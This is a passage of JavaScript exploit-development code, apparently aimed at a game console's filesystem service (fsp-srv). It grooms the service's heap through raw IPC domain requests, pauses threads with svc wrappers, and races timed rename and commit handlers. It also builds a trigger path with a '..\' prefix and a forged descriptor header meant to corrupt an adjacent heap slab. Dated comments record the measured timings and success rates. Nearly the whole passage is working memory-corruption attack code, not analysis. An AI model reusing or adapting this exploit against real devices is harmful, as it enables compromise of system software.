    const arenasFor = count => Math.ceil(count / BULK_OBJECT_LIMIT);
    const needed = arenasFor(gapObjects) + 1 + arenasFor(pressureObjects);
    const live = [];

    if (liveSessions + needed > SESSION_CEILING) {
        return {ok: false, live,
            detail: "the population needs " + needed + " sessions on top of " + liveSessions +
                ", over the ceiling of " + SESSION_CEILING};
    }

    const burst = await settleBracket(readerSession, packet,
                                      () => openPopulation(packet, gapObjects, "the gap burst"));

    if (!burst.result.ok) {
        return {ok: false, live: burst.result.arenas, detail: burst.result.detail};
    }

    const gapExpected = gapObjects * OBJECT_BYTES + arenasFor(gapObjects) * SESSION_BYTES;

    await step("Holding the gap burst", settledSample(burst.after),
               "objects=" + burst.result.count +
               " settled=" + describeSettledBytes(burst.bytes, gapExpected) +
               " sessions=" + liveSessions);

    const pressure = await settleBracket(readerSession, packet,
                                         () => openPopulation(packet, pressureObjects, "the pressure"));

    if (!pressure.result.ok) {
        closePopulation(live);
        return {ok: false, live: [], detail: pressure.result.detail};
    }

    live.push(...pressure.result.arenas);

    const groupObjects = PRESSURE_GROUPS * 59;
    const groups = await settleBracket(readerSession, packet, () => openGroups(packet, PRESSURE_GROUPS));

    if (!groups.result.ok) {
        closePopulation(live);
        return {ok: false, live: [], detail: groups.result.detail};
    }

    live.push(...groups.result.arenas);

    await step("Holding the pressure", settledSample(pressure.after),
               "pages=" + PRESSURE_PAGES +
               " objects=" + pressure.result.count +
               " settled=" + describeSettledBytes(pressure.bytes,
                                                  pressureObjects * OBJECT_BYTES + arenasFor(pressureObjects) * SESSION_BYTES) +
               " sessions=" + liveSessions + "/" + SESSION_CEILING);

    await step("Holding the 0xD0 groups", settledSample(groups.after),
               "groups=" + PRESSURE_GROUPS + " objects=" + groupObjects +
               " pages=" + PRESSURE_GROUPS * 3 +
               " settled=" + describeSettledBytes(groups.bytes,
                                                  groupObjects * GROUP_OBJECT_BYTES + groups.result.arenas.length * SESSION_BYTES) +
               " sessions=" + liveSessions + "/" + SESSION_CEILING);

    const closed = await settleBracket(readerSession, packet, () => {
        let released = 0;

        for (const batch of burst.result.batches) {
            released += closeChildren(batch.arena.session, batch.objects, packet);
        }

        return released;
    });

    await step("Closing the gap burst", settledSample(closed.after),
               "closed=" + closed.result + "/" + burst.result.count +
               " settled=" + (closed.bytes === null ? "unread" : hex(closed.bytes)) +
               " sessions=" + liveSessions);

    /* The burst's arenas are empty: closing them is one IPC each and gives the sessions back. */
    closePopulation(burst.result.arenas);

    /*
     * The fence right after the close, so the only page-demanding allocation between the parked
     * return and this one is the fence itself: it takes the gap's bottom page and P lands on the
     * one above. The pressure and the groups ran while the burst was still open, so they could
     * not drain the run the fence is about to bound.
     */
    const fence = await settleBracket(readerSession, packet,
                                      () => openPopulation(packet, GAP_EDGE, "the gap fence"));

    if (!fence.result.ok) {
        closePopulation(live);
        return {ok: false, live: [], detail: fence.result.detail};
    }

    live.push(...fence.result.arenas);

    await step("Fencing the gap", settledSample(fence.after),
               "objects=" + fence.result.count +
               " settled=" + describeSettledBytes(fence.bytes,
                                                  GAP_EDGE * OBJECT_BYTES + SESSION_BYTES) +
               " sessions=" + liveSessions);

    return {ok: true, live, gapObjects, pressureObjects};
}

/**
 * Read the counter across a quiet window, with nothing of ours running.
 *
 * cmd 1009 answers with the minimum free since the previous read, so the pre-window sample is
 * the trough of whatever ran just before (the pause itself allocates). A window with no
 * deposit therefore reads back the same value: the level never leaves its own minimum. A
 * climb is a deposit, and dividing it by the light's own bytes names its rate.
 */
async function probeSilenceWindow(readerSession, packet, windowMs) {
    const before = sampleFree(readerSession, packet);

    await waitMs(windowMs);

    const after = sampleFree(readerSession, packet);
    const delta = before.ok && after.ok ? after.free - before.free : null;

    return {before, after, delta, windowMs};
}

function describeSettledPage(bytes) {
    if (bytes === null) {
        return "unread";
    }

    if (bytes === EXPECTED_PAGE_BYTES) {
        return hex(bytes) + " page";
    }

    if (bytes === (PAGE_OBJECTS - 1) * OBJECT_BYTES) {
        return hex(bytes) + " chunks";
    }

    return hex(bytes) + " odd";
}

function sampleFree(session, packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    return parseCounterReply(packet);
}

/*
 * The pause primitives' runtime half. The three svc wrappers come from the static scan of
 * this build's SDK (CivSwitchFS - Research/ghidra/nso/sdk_uncompressed.nso, image offset
 * minus the 0x100 NSO header), validated there against four wrappers already qualified on
 * console. Reading their instruction words back says the mapping survived this boot.
 */
function verifyPausePrimitives() {
    const checks = [
        {label: "SetThreadPriority", at: SVC_SetThreadPriority, words: [0xD40001A1, 0xD65F03C0]},
        {label: "GetThreadId", at: SVC_GetThreadId, words: [0xF81F0FE0, 0xD40004A1]},
        {label: "SetThreadActivity", at: SVC_SetThreadActivity, words: [0xD4000641, 0xD65F03C0]}
    ];
    const verdicts = [];

    for (const check of checks) {
        const first = Number(read32(check.at)) >>> 0;
        const second = Number(read32(check.at + 4n)) >>> 0;

        if (first === check.words[0] && second === check.words[1]) {
            verdicts.push(check.label + "=ok");
        } else {
            verdicts.push(check.label + "=MISMATCH(" + hex(first) + "," + hex(second) + ")");
        }
    }

    return verdicts.join(" ");
}

/*
 * E2: enumerate the game's nn::os threads once, pausing nothing. The log is the pause set's
 * ground truth (count, priorities, cores), and a failure here says the walk or the wrappers
 * are wrong while the console is still in a clean state.
 */
function describePausePrimitives() {
    const verdict = verifyPausePrimitives();
    const selfTid = getCurrentThreadId();
    const threads = listGameThreads();

    if (!threads) {
        note("threads: list unavailable, self=0x" + selfTid.toString(16) + " " + verdict);
        return null;
    }

    const cores = {};

    for (const thread of threads) {
        const key = String(thread.core);
        cores[key] = (cores[key] || 0) + 1;
    }

    const coreText = Object.keys(cores).sort().map(core => core + ":" + cores[core]).join(",");

    note("threads: count=" + threads.length +
        " cores=" + coreText +
        " self=0x" + selfTid.toString(16) + " " + verdict);

    for (let index = 0; index < threads.length; index += 12) {
        const slice = threads.slice(index, index + 12);
        const text = slice.map(thread =>
            "0x" + thread.handle.toString(16) + "/p" + thread.priority + "/c" + thread.core).join(" ");

        note("threads[" + index + "]: " + text);
    }

    return {threads, selfTid};
}

/*
 * ConvertToDomain is a control request, so its reply boxes SFCO at the domain
 * header offset rather than at the later command box. The object id follows the
 * result word, and its offset is read from the reply, then bounds checked.
 */
function openDomainRoot(session, packet) {
    prepPacket(packet, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return failure("magic", "reply magic " + hex(magic) + " is not SFCO");
    }

    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + 4 > PACKET_BYTES) {
        return failure("bounds", "root id at " + hex(start) +
            " outside the packet");
    }

    const root = Number(read32(packet + BigInt(start))) >>> 0;

    return root ? {ok: true, root} : failure("empty", "root id is zero");
}

/*
 * Open one class-2 object per page slot. A domain reply puts its SFCO box at the
 * command box offset, and the object id sits right after it, so every field is
 * read at a constant offset inside the packet we own.
 */
/*
 * One domain command on an already converted root, in the same two-level wire form as
 * `openPageChildren`: outer domain header carrying the root object, inner CMIF carrying the
 * command. A flat packet is not the same message and the server answers 0x2 or 0xc8.
 */
function openDomainCommand(session, root, command, packet) {
    prepPacket(packet, 4, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(packet + 0x12n, 16n);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0};
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0, magic};
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
    const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
    const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;
    const ok = result === 0 && objectCount === 1 && objectId !== 0;

    return {ok, transport, result, object: objectId};
}

function openPageChildren(session, root, packet, count = PAGE_OBJECTS) {
    const objects = [];

    for (let index = 0; index < count; index++) {
        prepPacket(packet, 4, 12, [
            [16, 1], [18, 0x10], [20, root],
            [32, CMIF_MAGIC], [40, DEVICE_OPEN_CMD]
        ]);
        write16(packet + 0x12n, 16n);

        const transport = Number(sendIPC(session, packet)) >>> 0;

        if (transport !== 0) {
            return Object.assign(failure("transport", "object " + index +
                " transport=" + hex(transport)), {objects});
        }

        const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

        if (magic !== SFCO_MAGIC) {
            return Object.assign(failure("magic", "object " + index +
                " reply magic " + hex(magic) + " is not SFCO"), {objects});
        }

        const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
        const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
        const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;

        if (result !== 0 || objectCount !== 1 || !objectId) {
            return Object.assign(failure("open", "object " + index + " result=" + hex(result) +
                " count=" + objectCount + " id=" + hex(objectId)), {objects});
        }

        objects.push(objectId);
    }

    return {ok: true, objects};
}

function closeChildren(session, objects, packet) {
    let failures = 0;

    for (const objectId of objects) {
        if (closeDomainObjectNow(session, objectId, packet) !== 0) {
            failures++;
        }
    }

    return failures;
}

/*
 * The verdict's log line: the classification first, then the evidence series run-length
 * compressed -- a point prints only when the level moves, plus the tail, so the steps and the
 * declines stay visible without a line per sample.
 */
function describeLandingVerdict(verdict) {
    if (!verdict.ok) {
        return "verdict=unread reason=" + verdict.reason + " samples=" + verdict.samples;
    }

    let flatText;

    if (verdict.flatAtMs === null) {
        flatText = "none";
    } else {
        flatText = "+" + verdict.flatAtMs + "ms";
    }

    return "verdict=" + verdict.verdict +
        " flat=" + flatText +
        " max=" + hex(verdict.maxFree) +
        " tail=" + hex(verdict.lastFree);
}

function landingSeriesText(series) {
    const points = [];
    let previousFree = null;
    let tailPushed = false;

    for (const point of series) {
        if (previousFree !== null && point.free === previousFree) {
            tailPushed = false;
            continue;
        }

        points.push("+" + point.t + ":" + hex(point.free));
        previousFree = point.free;
        tailPushed = true;
    }

    if (!tailPushed && series.length > 0) {
        const lastPoint = series[series.length - 1];

        points.push("+" + lastPoint.t + ":" + hex(lastPoint.free));
    }

    return "series=[" + points.join(" ") + "]";
}

/*
 * One cycle owns its domain session, the way the reserve-and-release arms that
 * already passed on this build do it. Reusing one session across cycles left the
 * domain table state of a cycle visible to the next one, which no earlier run
 * ever measured.
 */
/*
 * Close a pass's lights and watch the counter until their free has landed.
 *
 * `targetFree` is the free the pass found before it opened its lights: once the closes have
 * returned everything, the counter is back there. The watch polls for it rather than sleeping a
 * fixed time, because the deferral is what the next pass has to wait out -- and measuring it
 * costs a counter read instead of a guess.
 *
 * The verdict line also carries whether the reply had a CMIF body at all: a domain dispose
 * answers with a bare stub, so `no-sfco` on every close is the protocol's normal shape, not a
 * failure.
 *
 * `wholeArena` is EXP-POP-01's release mode: one close destroys the session's domain table
 * and every light on it, instead of one close per light. The landing watch is identical, so
 * the two modes' returns are comparable line for line.
 */

async function closePassAndMeasure(lights, packet, readerSession, label, targetFree, wholeArena) {
    if (lights.length === 0) {
        return;
    }

    const before = sampleFree(readerSession, packet);
    /* The landing evidence: every sample the pass's own wait takes, t in ms since the closes. */
    const landingSeries = [];
    let failures = 0;
    let sessionClose = 0;
    let accepted = 0;
    let refused = 0;
    let noSfco = 0;
    let firstRefusal = 0;

    if (wholeArena) {
        sessionClose = Number(closeHandle(lights[0].session)) >>> 0;
        note(label + ": tearing the window arena down whole, " + lights.length + " lights on its table");
    } else {
        for (const light of lights) {
            const transport = Number(closeDomainObjectNow(light.session, light.object, packet)) >>> 0;

            if (transport !== 0) {
                failures++;
                continue;
            }

            const magic = Number(read32(packet + 0x20n)) >>> 0;

            if (magic !== 0x4F434653) {
                noSfco++;
                continue;
            }

            const result = Number(read32(packet + 0x28n)) >>> 0;

            if (result === 0) {
                accepted++;
            } else {
                refused++;

                if (firstRefusal === 0) {
                    firstRefusal = result;
                }
            }
        }
    }

    let curveSpent = 0;

    if (LANDING_CURVE) {
        const base = before.ok ? before.free : null;
        const curve = [];
        let spent = 0;

        for (const offset of LANDING_CURVE_MS) {
            if (offset > spent) {
                await waitMs(offset - spent);
                spent = offset;
            }

            const sample = sampleFree(readerSession, packet);

            if (!sample.ok) {
                curve.push("+" + offset + "ms:read-error");
            } else {
                curve.push("+" + offset + "ms:" +
                    (base === null ? hex(sample.free) : signedHex(sample.free - base)));
                landingSeries.push({t: offset, free: sample.free});
            }
        }

        curveSpent = spent;
        note(label + ": landing curve vs " + (base === null ? "?" : hex(base)) + " " + curve.join(" "));
    }

    const expected = lights.length * LIGHT_BYTES_ESTIMATE;
    const target = targetFree === null || targetFree === undefined ? null : targetFree;
    let landedAt = -1;
    let lastFree = null;
    let polls = 0;
    let settleMs = curveSpent;

    for (; polls < CLOSE_LANDING_POLLS; polls++) {
        await waitMs(CLOSE_LANDING_POLL_MS);
        settleMs += CLOSE_LANDING_POLL_MS;

        const sample = sampleFree(readerSession, packet);

        if (!sample.ok) {
            break;
        }

        lastFree = sample.free;
        landingSeries.push({t: settleMs, free: lastFree});

        if (target !== null && lastFree + COUNTER_JITTER_BYTES >= target) {
            landedAt = polls + 1;
            break;
        }
    }

    if (settleMs < CLOSE_SETTLE_FLOOR_MS) {
        if (LANDING_VERDICT) {
            /* The floor becomes the verdict's evidence window: the pad samples instead of
             * sleeping blind, and the reads' own round trips are the only added time. */
            while (settleMs < CLOSE_SETTLE_FLOOR_MS) {
                const step = Math.min(LANDING_VERDICT_STEP_MS, CLOSE_SETTLE_FLOOR_MS - settleMs);

                await waitMs(step);
                settleMs += step;

                const padSample = sampleFree(readerSession, packet);

                if (padSample.ok) {
                    landingSeries.push({t: settleMs, free: padSample.free});
                }
            }
        } else {
            await waitMs(CLOSE_SETTLE_FLOOR_MS - settleMs);
            settleMs = CLOSE_SETTLE_FLOOR_MS;
        }
    }

    const returned = before.ok && lastFree !== null ? lastFree - before.free : null;
    const toTarget = target !== null && lastFree !== null ? lastFree - target : null;
    let verdict = "chunks only";

    if (returned !== null && returned >= expected + 0x3000) {
        verdict = "PAGES RETURNED";
    }

    note(label + ": closed " + lights.length + " lights" +
        (wholeArena ? " whole=arena session=0x" + sessionClose.toString(16) : "") +
        " failed=" + failures +
        " accepted=" + accepted + " refused=" + refused +
        (noSfco > 0 ? " no-sfco=" + noSfco : "") +
        (refused > 0 ? " first=0x" + firstRefusal.toString(16) : "") +
        " returned=" + (returned === null ? "?" : signedHex(returned)) +
        " expected=" + hex(expected) +
        " target=" + (target === null ? "?" : hex(target)) +
        " toTarget=" + (toTarget === null ? "?" : signedHex(toTarget)) +
        " landed=" + (landedAt > 0 ? "poll " + landedAt + "/" + polls : "no (" + polls + " polls)") +
        " settle=" + settleMs + "ms -- " + verdict);

    if (LANDING_VERDICT) {
        const landing = classifyLanding(landingSeries);

        note(label + ": landing " + describeLandingVerdict(landing) +
            " " + landingSeriesText(landingSeries));
    }
}

function createArena(packet) {
    const session = openFspSession();

    if (!session) {
        return null;
    }

    liveSessions++;

    const root = openDomainRoot(session, packet);

    if (!root.ok) {
        closeHandle(session);
        return null;
    }

    return {session, root: root.root};
}

function createWindowArenas(packet, count) {
    const arenas = [];

    for (let index = 0; index < count; index++) {
        const window = createArena(packet);

        if (!window) {
            break;
        }

        arenas.push(window);
    }

    return arenas;
}

/*
 * Several roots, each on its own fsp-srv session. The fork's saturation spreads its objects
 * over more than the ten slots one domain root accepts, so the probe needs the same capacity.
 * A failed root closes the sessions already opened instead of leaking them.
 */
function openBurst(arena, packet, count) {
    const page = openPageChildren(arena.session, arena.root, packet, count);

    if (!page.ok) {
        /*
         * A burst that dies half way leaves its objects open. On a table this close to its
         * cap that is a hundred pages of leak, and the next run enters on a heap it never
         * chose, so the partial list travels back with the failure.
         */
        const opened = page.objects ? page.objects.slice() : [];

        if (opened.length > 0) {
            closeChildren(arena.session, opened, packet);
        }

        return {ok: false, detail: "burst open " + page.detail + " released=" + opened.length};
    }

    return {ok: true, session: arena.session, root: arena.root, objects: page.objects};
}

/*
 * A burst of any command on one arena. cmd 1200 objects are 0xD0 each (a three-page slab per 59),
 * so a batched burst is also the only cheap way to compete for three-page extents: 480 of them
 * fit one session where 128-per-page objects would need six.
 */
function openCommandBurst(arena, packet, count, command) {
    const objects = [];

    for (let index = 0; index < count; index++) {
        const opened = openDomainCommand(arena.session, arena.root, command, packet);

        if (!opened.ok) {
            return {ok: false, objects, detail: "object " + index + " result=" + hex(opened.result)};
        }

        objects.push(opened.object);
    }

    return {ok: true, objects};
}

function releaseBurst(burst, packet) {
    if (!burst || !burst.ok) {
        return 0;
    }

    return closeChildren(burst.session, burst.objects, packet);
}

function describeStep(label, before, after, remark) {
    const delta = before.ok && after.ok ? after.free - before.free : null;

    return label +
        ": free=" + (after.ok ? hex(after.free) : "read-error") +
        " delta=" + (delta === null ? "?" : hex(delta)) +
        (remark ? " " + remark : "");
}

/*
 * Every class counter that moved between two readings, one compact hex line. The deposit the
 * late mix pays will read as drops in the class-51 family (frees landing as cached chunks),
 * and the step boundary that carries the drop names the step whose returns paid it.
 */
function describeClassMovers(previous, current) {
    const parts = [];

    for (let index = 0; index < Math.min(previous.length, current.length); index++) {
        const moved = current[index] - previous[index];

        if (moved !== 0) {
            parts.push("c" + index + (moved > 0 ? "+" : "") + moved.toString(16));
        }
    }

    return parts.join(",");
}

function signedHex(value) {
    if (!Number.isFinite(value)) {
        return "?";
    }

    if (value < 0) {
        return "-" + hex(-value);
    }

    return hex(value);
}

// ----- Placement wave -----

/*
 * The wave the fork fires after its grooming, on the heap the grooming just shaped.
 *
 * A rename of two 0x301 paths holds two class-42 chunks for the length of its handler, so two
 * renames in flight are the dose: 0xCC0 when both handlers are parked together, 0x660 when the
 * second one only starts after the first returned. A class-42 slab that has no free chunk left
 * answers with a whole page instead, and then the window reads 0x1000, not the dose. Every path
 * is absent, so the request allocates and frees its chunks, answers 0x202, and writes nothing.
 *
 * The block release already measured it: closing the 128 chunks of the block returns nothing, and the
 * next allocation is what hands the page back. That is why the kick runs before the baseline
 * read: the +0x1000 of the return must not sit in the window the guards are measured in.
 *
 * One gate starts the workers the composition needs, built before the pipeline ran: the
 * commit, the drainers, the two guards at 0 us and 50 us, and the trigger. The payload polls
 * the drainer and guard launch bytes from its own thread and fires the trigger once every
 * rename has been handed to the service; the trigger's worker then sends its seven copy
 * requests and reads the counter twice. The readback is the verdict.
 */

const WAVE_DIR = "/NS2_PLACE";
const RENAME_CMD = 5;
/*
 * Scheduling, measured on 2026-12-06. Giving each role its own priority step (guard0 above
 * guard1 above the trigger) makes a single core issue the two sends one after the other, and
 * the server then serves them sequentially: 0x660 on every run with no spread, 0x990 on five
 * runs out of six with a 50 us spread. Equal priority and 50 us is the only setting that read
 * the full 0xCC0, three runs out of three. Ordering is not what the dose needs; simultaneous
 * arrival is.
 */
/*
 * Every role runs at the borrowed base priority. Spreading nine roles over nine levels starved
 * all of them: launched at base+0..base+8, not one reached its send and the wave never ran
 * (2026-12-07). The base is the only level proven on this console, and the order inside it is
 * the launch order, which is the order the roles are pushed below.
 *
 * The trigger's position no longer depends on being above the guards: it is launched last but
 * its delay is short enough to leave before the first rename returns, which is what parked=4/4
 * measures.
 */
const WAVE_ORDERED_PRIORITIES = false;
const WAVE_PRIORITY_STEP = WAVE_ORDERED_PRIORITIES ? 1 : 0;
const TRIGGER_PRIORITY = 0;
const GUARD_PRIORITY_BASE = 0;
/*
 * Two renames, spread by 50 us: the guard-dose probe's configuration, the only one that read
 * the full 0xCC0 on this console (live=2/2 three runs out of three, WAVE-21). It is the fork's
 * own shape. The sweep adds the drainer renames ahead of them; its heaviest composition is
 * commit + three long drainers + two guards + trigger = seven handlers, which fits the S2
 * module's twelve-worker pool (ALLOC-13). The earlier five-session reading came from the S1
 * proxy (WAVE-19).
 *
 * The four-guard form this replaces needs seven handlers in flight at once and never held
 * (parked=1/4 at best on the last three runs whatever the lead, WAVE-24): the guards beyond
 * the fifth worker either wait in the queue without allocating, or return before the trigger
 * copies.
 *
 * Both guards clone at arm time; the domain table tolerated it on every 2026-12-07 run.
 */
const GUARD_DELAYS_NS = [0n, 50000n];
const GUARDS_CLONED_EARLY = 2;
const WAVE_GUARDS = GUARD_DELAYS_NS.length;
/*
 * The drainers. Four armed renames cover f <= 6: three longs, each holding both 0x301 paths,
 * and one short whose destination copy falls in class 41 and therefore takes one class-42
 * chunk instead of two. The sweep launches only the mix its f needs.
 *
 * The pad stays armed for the no-drainer form, but it is not launched while the drainers are:
 * the drainers already spend the free list the pad was there to spend, and a sixth handler
 * only competes for the service's workers.
 */
const USE_DRAINERS = true;
const WAVE_MAX_DRAINERS = 4;
const DRAINER_PATH_BYTES = 0x301;
const DRAINER_SHORT_DEST_BYTES = 0x40;
const DRAIN_STEP_NS = 50000n;
/*
 * The parking retry is off: SWEEP_ATTEMPTS_PER_F already re-measures the same f, and the
 * repeat is the more honest instrument because it reports the heap level it found. The
 * mechanism stays coded for the composition probes that read a single attempt's parking.
 * The fork gates its copy on the dose read; a linear ROP frame cannot branch on the counter
 * reply, so the post-attempt parked verdict plays the gate.
 */
const SWEEP_PARKING_RETRIES = 0;
/*
 * Attempts per f. The repeat is the differential that says whether an attempt leaves the heap
 * where it found it, not a second chance: the release hands page P to the first carve after it,
 * so a repeat at the same f measures the landscape the previous attempt left. Two repeats with
 * the same free level and the same dose say the state came back; a drift says every later f is
 * measured somewhere else, which is the measurement the campaign needs before it can trust a
 * multi-f sweep at all.
 */
/*
 * One attempt, at f = 0. The early chain hands over exactly one victim and the first attempt is
 * the only one that carves P: from the second on, P is already carved and the victim already
 * released, so the geometry under test is no longer the one the device built. A later attempt
 * cannot hit, and its shots cost console stability -- the 15:56 run died in the teardown after
 * fourteen of them. The f axis measured a quantity the late chain needed; this one does not.
 */
const SWEEP_ATTEMPTS_PER_F = 1;
/*
 * 2026-12-11, second cut: the f axis is off. The 12:25 run froze on the f=6 attempt (the log
 * stops at its launch, no Cleanup complete), the same shape as the 15:56 death after fourteen
 * attempts. Every step after the first reads unread:release by construction -- the first
 * attempt already carved P and released the victim -- so the axis never proved anything it
 * could use. The first attempt is the shot; a retry is a second pass, not another f.
 * SWEEP_ATTEMPTS_PER_F stays 1 so the loop keeps its shape if the axis comes back.
 */
const SWEEP_MAX_F = 0;
/*
 * The first attempt's class-42 pre-drain, off since 2026-12-11. It was armed to absorb the ~2
 * free chunks the head slab still holds at f=0 (WAVE-30), so that the guards' four chunks carve
 * the page instead of taking those two. The measurement retired it: the drainer is launched
 * before the guards and they only leave once its launch byte is set, which pushes their arrival
 * past the trigger's snapshot. Over the whole corpus, parking against the composition reads
 *
 *     drainer = 0   52 parked / 47 unparks      53 %
 *     drainer = 1    2 parked / 20 unparks       9 %
 *
 * The drainer buys two chunks of dose and pays 44 points of parking. The dose it bought was
 * never enough on its own anyway (52 proven runs, all `readback=original`), so the trade is a
 * loss. Left coded rather than deleted: it is the one precedent for a role that must be
 * launched *after* the guards if it ever comes back.
 */
const FIRST_ATTEMPT_DRAINER = false;
/* Snapshots of the two completion bytes while the handlers come in. */
/*
 * The trigger fires 200 us after the guard gate, on the worker's own sleep, so its request
 * reaches the server while both guard handlers still hold their chunks. The window was
 * measured at 130 us for the two done bytes to fall back to 0, which is why the first draft's
 * 80 us was too early: the trigger's own counter reads then landed before the guards had
 * allocated. This is the knob to sweep if the trigger's own charge reads zero.
 */
/*
 * The trigger fires on a fact, not on a clock: it waits for the flag each guard raises just
 * before its send, so its copy leaves within microseconds of the last guard rather than after
 * a delay nobody can tune. Production gates its trigger the same way.
 */
/*
 * The commit, which the fork and the production both run: its dirty blocks make the save-wide
 * mutex held for milliseconds, so the two guard handlers park with their buffers allocated
 * instead of racing. Without it the dose is an arrival race (0xCC0 five runs out of six, then
 * 0x990 or 0x660 when the sends drift apart).
 */
const RUN_COMMIT = true;
/*
 * Post-wave instrumentation only: nothing the verdict depends on touches this. After the wave
 * the class-42 state holds two all-free slabs -- the head, whose four chunks the guards gave
 * back, and the page the trigger carved, all five chunks free again. A returned page reads
 * +0x1000 of free space, and the pipeline's own yield windows never produced one (the head
 * still served five chunks at the wave), so the probe adds one window, then a demand the freed
 * pages cannot satisfy: a write past the file's end dirties a fresh 0x4000 block, a region-B
 * carve invisible to the counter. Only a deferred return that demand materialises can show.
 */
const RUN_HEAD_RETURN_PROBE = true;
const HEAD_PROBE_WINDOW_MS = 40;
const COMMIT_CMD = 10;
/*
 * One byte per 0x4000 block, 64 distinct blocks: eight dirtied at arm, 56 inside the wave.
 * The arm's eight only pre-warm the block cache; the 64-at-arm variant (2026-12-12) read a
 * 0.28 ms commit because the pipeline flushed those blocks before the first attempt. The
 * wave's 56 dirty at wave time, so cmd 10 flushes the full set (~14.6 ms, WAVE-21). One
 * dirty block = 0.3 ms.
 */
const COMMIT_FILE_BYTES = 0x100000;
const COMMIT_BLOCK_STRIDE = 0x4000;
const COMMIT_ARM_WRITES = 8;
const COMMIT_WAVE_WRITES = 56;
const COMMIT_PATH = WAVE_DIR + "/commit";
const GATE_COMMIT_RELEASE = 0x420;
const GATE_COMMIT_LAUNCHED = 0x428;
const START_COMMIT = 0x530;
const DONE_COMMIT = 0x538;
/*
 * The lead between the commit going in flight and the renames being released. The fork's own
 * value: two milliseconds, so the guards arrive deep inside the commit's write stream, where
 * the save-wide mutex is held block after block, and their handlers park behind it instead of
 * racing the stream's start. Our 200 us came from the guard-dose probe, which measured the
 * dose, not the parking: it landed the guards at the first write's dispatch boundary, and the
 * parking lived or died with microsecond drift (alive 2026-12-08 12:40 and 14:20, dead on all
 * seven attempts at 14:46: the handlers served through, the trigger's copies took the guards'
 * freshly freed chunks by LIFO, and the header wrote 0x330 early, inside P). The earlier 2 ms
 * reading of 2026-12-07 predates the sweep's drainer stage, which now spaces the renames behind
 * the lead; a deep-stream arrival is the fork's measured law, not that four-guard form's.
 */
const RELEASE_LEAD_NS = 2000000n;
/*
 * The fork's trigger path, read from `fieldPayload` in its `stage2-cache-channel.cjs`: the
 * buffer is `aim + tail + 1` bytes, the `..\` prefix sits at 0, and the forged descriptor
 * header sits at offset `aim` *inside* the path. The aim is a distance between the buffer and
 * the array, not a copy length.
 */
/*
 * The aim, and the length it forces on the path. It stays inside one page on purpose: the long
 * path needs a descriptor past 0x1000, the transport refuses it (0xCE01 on all seven sends,
 * measured 2026-12-10), and a longer copy would overwrite heap we do not own.
 *
 * The law is d = 0x1000 - c: the trigger's 0x301 scratch is one chunk of a class-42 page, and
 * the descriptor array is chunk 0 of the class-51 slab one page above it. c is the scratch's
 * offset in its page, and it is the one term the chain never measured. Its two states are the
 * dose's own signatures, and only two states exist: the guards take their chunks by pairs (two
 * paths per rename), so P holds either four chunks (0x1D20, c = 0xCC0, d = 0x340) or two
 * (0x16C0, c = 0x660, d = 0x9A0). Three chunks never happens, and the two-chunk state is
 * unreachable anyway: the FS refuses a 0x9B3 descriptor (0xCE01 on all seven sends, measured
 * 2026-12-10). So the four-chunk runs are the only ones this aim can hit, and a 0x1610 charge
 * marks a run this aim must ignore.
 */
/*
 * Six, the value the page-carving runs used: 0x1d20 (page + four chunks + transient) and
 * 0x16c0. Nine changed nothing, because the fills are transient and only the request after
 * them decides whether the slab carves. Six it is, so the configuration matches the one whose
 * dose is known.
 */
const SCRATCH_FILL = 6;
const TRIGGER_AIM = 0x340;
const TRIGGER_HEADER_BYTES = 0x12;
const TRIGGER_PATH_BYTES = TRIGGER_AIM + TRIGGER_HEADER_BYTES + 1;
/*
 * The trigger's request template stride, the same 0x80 the commit's table uses: one immutable
 * request per nul-write segment, restored by the frame before every send.
 */
const TRIGGER_TEMPLATE_STRIDE = 0x80;
/*
 * One reply slot per copy: the CMIF header a GetEntryType leaves at +0x10, four words of magic,
 * padding, result and first output. Seven slots fit the 0x100 page the reply table lives in.
 */
const WRITE_REPLY_BYTES = 16;

/*
 * The production header, verbatim from config.CACHE_ALIAS_PREFIX: the entry's logical offset
 * (0x01400000 little-endian), the range, the data flag and the NUL that leaves the entry clean.
 * A zero byte ends the path, so the copy cannot carry them; the buffer holds 0x42 where a zero
 * belongs and each copy's own NUL terminator writes it, one byte per request, longest first.
 */
const TRIGGER_ALIAS_PREFIX = [
    0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
    0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
    0x01, 0x00
];
const ALIAS_OFFSET = 0x1400000;
const READBACK_BYTES = 16;
/*
 * The readback fan-out, and the span fill with it. A class-51 span is 3 pages, 8 chunks of
 * 0x600, so eight candidates own every chunk the aim can land in. The fork opens its targets
 * for the span fill first and reads them as the candidates afterwards; this is that same
 * object, not an extra population, and a complete span is the state the fork builds anyway.
 */
const READBACK_FANOUT = 8;
const GATE_GROUP_RELEASED = 0x400;
const DONE_GUARD_BASE = 0x500;
const DONE_TRIGGER = 0x528;
const START_TRIGGER = 0x550;

/*
 * One immutable request per dirty block, 0x80 bytes each: 64 blocks is 0x2000, one page. A
